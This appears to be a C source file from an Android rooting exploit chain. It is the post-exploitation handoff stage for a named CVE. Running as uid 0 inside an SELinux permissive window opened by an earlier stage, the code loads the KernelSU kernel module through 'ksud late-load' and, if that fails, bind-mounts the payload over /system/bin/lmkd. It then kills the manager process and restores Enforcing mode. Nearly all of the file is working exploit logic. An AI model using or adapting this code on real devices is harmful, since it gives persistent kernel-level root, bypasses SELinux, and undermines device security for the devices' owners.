/*
 * ksu_boot.c — KernelSU late-load handoff for the CVE-2026-99491 endgame.
 *
 * The caller runs with uid 0 and the patched capability set inside the
 * permissive window opened by the parent's AVC grant.  The service already
 * staged the discovered manager `ksud` payload as an executable file inside
 * the private shell-owned 0711 run directory.  This file follows the shared
 * Sesame handoff behaviour:
 *
 *   - probe `late-load --help` for `--kmi` and `--allow-shell` (and optional
 *     `--package-name`), and ask `boot-info current-kmi` when available;
 *   - run `ksud late-load --kmi <kmi> --allow-shell`; with `--package-name`,
 *     point its manager restart at a non-existent package so the caller stays
 *     foreground, then stop the real manager process separately;
 *   - wait boundedly for `kernelsu` in /proc/modules, retrying through a
 *     temporary /system/bin/lmkd bind mount if the first load does not appear;
 *   - wait boundedly for the installed `/data/adb` userspace before success;
 *   - restore Enforcing on every exit path.
 *
 * `ksud late-load` daemonizes and resets stdio; the short-lived CLI process
 * exiting is not evidence of a load, so readiness comes only from /proc/modules
 * and the installed userspace.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"

#define KSU_KSud          "/data/adb/ksud"
#define KSU_BIN_KSud      "/data/adb/ksu/bin/ksud"
#define KSU_LMKD          "/system/bin/lmkd"
#define KSU_SKIP_PACKAGE  "gl.ghostlock.no-manager"
/* The run directory is created by the shell UserService (uid 2000).  The
 * post-credential-patch child has uid 0, so validate the fixed shell owner
 * instead of getuid(); both parent and child refer to the same directory. */
#define KSU_SHELL_UID     2000u
#define CVE99491_RUN_PREFIX "/data/local/tmp/ghostlock-cve99491-"

#define KSU_PROBE_TIMEOUT_MS     20000L
#define KSU_BOOT_INFO_TIMEOUT_MS  5000L
#define KSU_LATE_LOAD_TIMEOUT_MS 30000L

static char g_ksu_run_dir[192];

/* Same private shell-created directory contract as exp.c. */
static int ksu_run_init(void)
{
    const char *dir = getenv("CVE99491_RUN_DIR");
    const char *prefix = CVE99491_RUN_PREFIX;
    size_t pre = strlen(prefix), len;
    struct stat st;

    if (!dir || strncmp(dir, prefix, pre) != 0)
        return -1;
    len = strlen(dir);
    if (len <= pre || len >= sizeof(g_ksu_run_dir) - 64)
        return -1;
    for (const char *p = dir + pre; *p; p++) {
        unsigned char c = (unsigned char)*p;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '-' || c == '_'))
            return -1;
    }
    if (lstat(dir, &st) != 0 || !S_ISDIR(st.st_mode) ||
        st.st_uid != KSU_SHELL_UID || (st.st_mode & 0777) != 0711)
        return -1;
    memcpy(g_ksu_run_dir, dir, len + 1);
    return 0;
}

/* An explicit KSU input must be a direct regular file inside the run dir. */
static int ksu_input_file(const char *p, char *out, size_t cap)
{
    size_t rl = strlen(g_ksu_run_dir);
    struct stat st;

    if (!p || p[0] != '/' || strncmp(p, g_ksu_run_dir, rl) != 0 ||
        p[rl] != '/' || !p[rl + 1] || strlen(p) >= cap)
        return -1;
    for (const char *q = p + rl + 1; *q; q++) {
        unsigned char c = (unsigned char)*q;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-'))
            return -1;
    }
    if (strstr(p + rl + 1, "..") || lstat(p, &st) != 0 ||
        !S_ISREG(st.st_mode) || st.st_size <= 0 ||
        st.st_uid != KSU_SHELL_UID)
        return -1;
    snprintf(out, cap, "%s", p);
    return 0;
}

static int ksu_env_input(const char *name, char *out, size_t cap)
{
    return ksu_input_file(getenv(name), out, cap);
}

static long ksu_now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static void ksu_sleep_ms(long ms)
{
    struct timespec ts;

    if (ms <= 0)
        return;
    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) != 0 && errno == EINTR)
        ;
}

/* The shell domain may be denied /proc/sys/kernel/osrelease; uname() does
 * not depend on procfs permissions and returns the same release string. */
static void kernel_release(char *rel, size_t cap)
{
    struct utsname u;

    if (uname(&u) == 0)
        snprintf(rel, cap, "%s", u.release);
    else if (cap)
        rel[0] = 0;
}

static int read_int_file(const char *path)
{
    char b[32];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/* Keep the diagnostic log across a panic: stdout points at ksu.out. */
static void ksu_sync(void)
{
    (void)fsync(STDOUT_FILENO);
}

static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY | O_CLOEXEC);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    close(f);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}

static int valid_kmi(const char *s)
{
    const char *p = s;
    int digits = 0;

    if (!s || strncmp(p, "android", 7) != 0)
        return 0;
    p += 7;
    while (*p >= '0' && *p <= '9') {
        p++;
        digits++;
    }
    if (!digits || *p != '-')
        return 0;
    p++;
    digits = 0;
    while (*p >= '0' && *p <= '9') {
        p++;
        digits++;
    }
    if (!digits || *p != '.')
        return 0;
    p++;
    digits = 0;
    while (*p >= '0' && *p <= '9') {
        p++;
        digits++;
    }
    return digits && !*p;
}

static void derive_kmi(const char *rel, char *kmi, size_t cap)
{
    const char *ap = strstr(rel, "-android");
    const char *dot = strchr(rel, '.');

    if (ap && dot) {
        char candidate[64];

        snprintf(candidate, sizeof candidate, "android%d-%d.%d",
                 atoi(ap + 8), atoi(rel), atoi(dot + 1));
        if (valid_kmi(candidate)) {
            snprintf(kmi, cap, "%s", candidate);
            return;
        }
    }
    printf("[!] ksu: cannot derive KMI from %s, using %s\n", rel, kmi);
}

static int wait_child_bounded(pid_t p, int *status, long wait_ms)
{
    long deadline = ksu_now_ms() + wait_ms;

    for (;;) {
        pid_t r = waitpid(p, status, WNOHANG);

        if (r == p)
            return 0;
        if (r < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (ksu_now_ms() >= deadline)
            return -1;
        ksu_sleep_ms(10);
    }
}

/* Run av[0] (absolute path) and capture stdout+stderr, draining the pipe
 * without allowing an oversized output or a stuck process to hang us. */
static int run_capture(char *const av[], char *out, size_t cap,
                       long timeout_ms)
{
    int pfd[2];
    pid_t p;
    size_t used = 0;
    long deadline;
    int st = 0, timed_out = 0, read_done = 0;

    if (cap)
        out[0] = 0;
    if (pipe(pfd) < 0)
        return -1;
    p = fork();
    if (p < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0) {
        int nf = open("/dev/null", O_RDONLY);

        if (nf >= 0) {
            dup2(nf, STDIN_FILENO);
            if (nf > STDERR_FILENO)
                close(nf);
        }
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        for (int i = 3; i < 1024; i++)
            close(i);
        execv(av[0], av);
        _exit(127);
    }
    close(pfd[1]);
    deadline = ksu_now_ms() + timeout_ms;
    while (!read_done) {
        struct pollfd pf;
        long left = deadline - ksu_now_ms();
        int pr;
        char buf[4096];
        ssize_t n;

        if (left <= 0) {
            timed_out = 1;
            break;
        }
        pf.fd = pfd[0];
        pf.events = POLLIN | POLLHUP;
        pf.revents = 0;
        pr = poll(&pf, 1, (int)(left > 100 ? 100 : left));
        if (pr < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (pr == 0)
            continue;
        n = read(pfd[0], buf, sizeof buf);
        if (n == 0) {
            read_done = 1;
            break;
        }
        if (n < 0) {
            if (errno == EINTR || errno == EAGAIN ||
                errno == EWOULDBLOCK)
                continue;
            break;
        }
        if (cap > 1 && used + 1 < cap) {
            size_t avail = cap - 1 - used;
            size_t take = (size_t)n < avail ? (size_t)n : avail;

            memcpy(out + used, buf, take);
            used += take;
        }
    }
    close(pfd[0]);
    if (cap)
        out[used < cap ? used : cap - 1] = 0;
    if (timed_out)
        kill(p, SIGKILL);
    if (wait_child_bounded(p, &st, timed_out ? 1000 : 2000) != 0) {
        kill(p, SIGKILL);
        (void)wait_child_bounded(p, &st, 1000);
        timed_out = 1;
    }
    if (timed_out)
        return -1;
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];

    if (!f)
        return 0;
    while (fgets(line, sizeof line, f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            fclose(f);
            return 1;
        }
    }
    fclose(f);
    return 0;
}

static int userspace_ready(void)
{
    struct stat st;

    if (stat(KSU_KSud, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_size <= 0 || access(KSU_KSud, X_OK) != 0)
        return 0;
    if (stat(KSU_BIN_KSud, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_size <= 0)
        return 0;
    return 1;
}

/* Polls for the module line; `tenths` is a count of 100ms sleeps. */
static int ksu_wait_module(int tenths)
{
    for (int i = 0; i < tenths; i++) {
        if (module_live())
            return 1;
        ksu_sleep_ms(100);
    }
    return module_live();
}

static int ksu_wait_userspace(int tenths)
{
    for (int i = 0; i < tenths; i++) {
        if (userspace_ready())
            return 1;
        ksu_sleep_ms(100);
    }
    return userspace_ready();
}

static int valid_pkg_name(const char *s)
{
    size_t n = strlen(s), label = 0;
    int dot = 0;

    if (n == 0 || n >= 128)
        return 0;
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)s[i];

        if (c == '.') {
            if (label == 0)
                return 0;
            label = 0;
            dot = 1;
            continue;
        }
        if (label == 0) {
            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')))
                return 0;
        } else if (!((c >= 'a' && c <= 'z') ||
                     (c >= 'A' && c <= 'Z') ||
                     (c >= '0' && c <= '9') || c == '_')) {
            return 0;
        }
        label++;
    }
    return dot && label > 0;
}

/* The package is staged explicitly by the app; no /data/app scan fallback. */
static int ksu_env_package(char *out, size_t cap)
{
    const char *pkg = getenv("CVE99491_PACKAGE");

    if (!pkg || !valid_pkg_name(pkg) || strlen(pkg) >= cap)
        return -1;
    snprintf(out, cap, "%s", pkg);
    return 0;
}

/* Stop the old manager process by PID without scripting `pidof`/`kill`. */
static pid_t find_manager_pid(const char *pkg)
{
    DIR *d = opendir("/proc");
    struct dirent *de;
    size_t plen = strlen(pkg);
    pid_t found = -1;

    if (!d)
        return -1;
    while ((de = readdir(d)) != NULL) {
        char path[64], buf[512];
        char *end = NULL;
        long pid;
        int fd, n;

        if (de->d_name[0] < '0' || de->d_name[0] > '9')
            continue;
        errno = 0;
        pid = strtol(de->d_name, &end, 10);
        if (errno != 0 || !end || *end != 0 || pid <= 1)
            continue;
        snprintf(path, sizeof path, "/proc/%ld/cmdline", pid);
        fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        n = (int)read(fd, buf, sizeof buf);
        close(fd);
        if (n <= 0)
            continue;
        {
            char *nul = memchr(buf, 0, (size_t)n);
            size_t arglen = nul ? (size_t)(nul - buf) : (size_t)n;

            if (arglen == plen && !memcmp(buf, pkg, plen)) {
                found = (pid_t)pid;
                break;
            }
        }
    }
    closedir(d);
    return found;
}

static int restore_enforcing(const char *where)
{
    if (write_text_file("/sys/fs/selinux/enforce", "1") != 0) {
        printf("[-] ksu: restore enforce write failed (%s) errno=%d\n",
               where, errno);
        return -1;
    }
    if (read_int_file("/sys/fs/selinux/enforce") != 1) {
        printf("[-] ksu: enforce is not 1 after restore (%s)\n", where);
        return -1;
    }
    return 0;
}

static void first_line(const char *src, char *out, size_t cap)
{
    size_t n = 0;
    const char *p = src;

    if (!cap)
        return;
    while (*p == ' ' || *p == '\t' || *p == '\r' || *p == '\n')
        p++;
    while (*p && *p != '\n' && *p != '\r' && n + 1 < cap)
        out[n++] = *p++;
    while (n > 0 && (out[n - 1] == ' ' || out[n - 1] == '\t'))
        n--;
    out[n] = 0;
}

static int run_late_load(const char *exe, const char *kmi, int use_pkg)
{
    char *av[10];
    char out[4096];
    int n = 0, rc;

    av[n++] = (char *)exe;
    av[n++] = (char *)"late-load";
    av[n++] = (char *)"--kmi";
    av[n++] = (char *)kmi;
    av[n++] = (char *)"--allow-shell";
    if (use_pkg) {
        av[n++] = (char *)"--package-name";
        av[n++] = (char *)KSU_SKIP_PACKAGE;
    }
    av[n] = NULL;
    out[0] = 0;
    rc = run_capture(av, out, sizeof out, KSU_LATE_LOAD_TIMEOUT_MS);
    if (use_pkg)
        printf("[ksu] %s late-load --kmi %s --allow-shell "
               "--package-name %s rc=%d\n",
               exe, kmi, KSU_SKIP_PACKAGE, rc);
    else
        printf("[ksu] %s late-load --kmi %s --allow-shell rc=%d\n",
               exe, kmi, rc);
    if (out[0])
        printf("[ksu] late-load output: %s%s\n", out,
               strlen(out) == sizeof out - 1 ? "..." : "");
    ksu_sync();
    return rc;
}

int ksu_boot_inline(unsigned long long slide)
{
    char lib[512], pkg[128], rel[128] = "", kmi[64] = "android12-5.10";
    char out[8192], answer[64] = "";
    int rc = -1;
    int if_pkg = 0;
    int probe_rc, lrc, bi_rc;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (ksu_run_init() != 0) {
        printf("[-] ksu: CVE99491_RUN_DIR missing or invalid\n");
        goto out;
    }
    if (ksu_env_input("CVE99491_LIBKSUD", lib, sizeof lib) != 0) {
        printf("[-] ksu: CVE99491_LIBKSUD missing or invalid\n");
        goto out;
    }
    if (ksu_env_package(pkg, sizeof pkg) != 0) {
        printf("[-] ksu: CVE99491_PACKAGE missing or invalid\n");
        goto out;
    }
    if (chmod(lib, 0755) != 0)
        printf("[!] ksu: chmod %s failed: %s\n", lib, strerror(errno));
    kernel_release(rel, sizeof rel);
    derive_kmi(rel, kmi, sizeof kmi);
    printf("[ksu] inline uid=%u euid=%u slide=%#llx lib=%s pkg=%s "
           "kmi=%s enforce=%d\n",
           (unsigned)getuid(), (unsigned)geteuid(), slide, lib, pkg, kmi,
           read_int_file("/sys/fs/selinux/enforce"));
    ksu_sync();
    if (module_live()) {
        printf("[ksu] kernelsu already live, skipping late-load\n");
        if (!ksu_wait_userspace(50)) {
            printf("[-] ksu: module live but /data/adb userspace is not ready\n");
            goto out;
        }
        printf("[ksu] module live, userspace ready\n");
        rc = 0;
        goto out;
    }

    /* The authoritative interface probe after root: `late-load --help` must
     * exit 0 and advertise both flags this handoff passes. */
    out[0] = 0;
    {
        char *probe[] = {
            lib, (char *)"late-load", (char *)"--help", NULL
        };

        probe_rc = run_capture(probe, out, sizeof out,
                               KSU_PROBE_TIMEOUT_MS);
    }
    printf("[ksu] probe: late-load --help rc=%d out=%s\n", probe_rc, out);
    if (probe_rc != 0 || !strstr(out, "--kmi") ||
        !strstr(out, "--allow-shell")) {
        printf("[-] ksu: late-load interface missing rc=%d kmi=%d "
               "allow-shell=%d source=%s\n", probe_rc,
               strstr(out, "--kmi") != NULL,
               strstr(out, "--allow-shell") != NULL, lib);
        goto out;
    }
    if_pkg = strstr(out, "--package-name") != NULL;
    printf("[ksu] late-load interface confirmed (rc=%d --kmi=1 "
           "--allow-shell=1 --package-name=%d)\n", probe_rc, if_pkg);

    /* The manager's own KMI, now that it can be asked.  A first line that is
     * not a KMI leaves the uname-derived value in place. */
    out[0] = 0;
    {
        char *bi[] = {
            lib, (char *)"boot-info", (char *)"current-kmi", NULL
        };

        bi_rc = run_capture(bi, out, sizeof out,
                            KSU_BOOT_INFO_TIMEOUT_MS);
    }
    first_line(out, answer, sizeof answer);
    if (valid_kmi(answer)) {
        printf("[ksu] kmi: manager answer '%s' (resolver '%s') rc=%d\n",
               answer, kmi, bi_rc);
        snprintf(kmi, sizeof kmi, "%s", answer);
    } else {
        printf("[ksu] kmi: no manager answer ('%s'); using '%s' rc=%d\n",
               answer[0] ? answer : "empty", kmi, bi_rc);
    }
    printf("[ksu] late-load kmi=%s source=%s\n", kmi, lib);
    if (chmod(lib, 0755) != 0)
        printf("[!] ksu: chmod %s failed: %s\n", lib, strerror(errno));

    lrc = run_late_load(lib, kmi, if_pkg);
    if (!ksu_wait_module(20)) {
        printf("[*] ksu: late-load did not load; retrying via the "
               "/system/bin/lmkd bind mount (first rc=%d)\n", lrc);
        (void)umount2(KSU_LMKD, MNT_DETACH);
        if (access(KSU_LMKD, F_OK) == 0 &&
            mount(lib, KSU_LMKD, NULL, MS_BIND, NULL) == 0) {
            printf("[*] ksu: mounted %s over %s\n", lib, KSU_LMKD);
            (void)run_late_load(KSU_LMKD, kmi, if_pkg);
            if (umount2(KSU_LMKD, MNT_DETACH) != 0)
                printf("[!] ksu: umount %s failed: %s\n", KSU_LMKD,
                       strerror(errno));
        } else {
            printf("[!] ksu: /system/bin/lmkd bind mount unavailable: %s\n",
                   strerror(errno));
        }
    }
    if (!ksu_wait_module(50)) {
        printf("[!] ksu: late-load did not load kernelsu (exit=%d)\n", lrc);
        printf("[!] ksu: /proc/modules kernelsu entry not present\n");
        ksu_sync();
        goto out;
    }
    printf("[+] ksu: kernelsu module live\n");
    ksu_sync();
    if (!ksu_wait_userspace(200)) {
        printf("[-] ksu: module live but /data/adb userspace is not ready\n");
        ksu_sync();
        goto out;
    }
    printf("[+] ksu: userspace ready (%s)\n", KSU_KSud);
    if (if_pkg) {
        pid_t mp = find_manager_pid(pkg);

        if (mp > 0) {
            int krc = kill(mp, SIGKILL);

            printf("[*] ksu: manager stop: pkg=%s pid=%d rc=%d\n",
                   pkg, (int)mp, krc);
        } else {
            printf("[*] ksu: manager stop: pkg=%s pid=none\n", pkg);
        }
    }
    rc = 0;

out:
    if (restore_enforcing("handoff") != 0)
        rc = -1;
    printf("[ksu] handoff result=%s module=%d userspace=%d enforce=%d\n",
           rc == 0 ? "ok" : "fail", module_live(), userspace_ready(),
           read_int_file("/sys/fs/selinux/enforce"));
    ksu_sync();
    return rc;
}
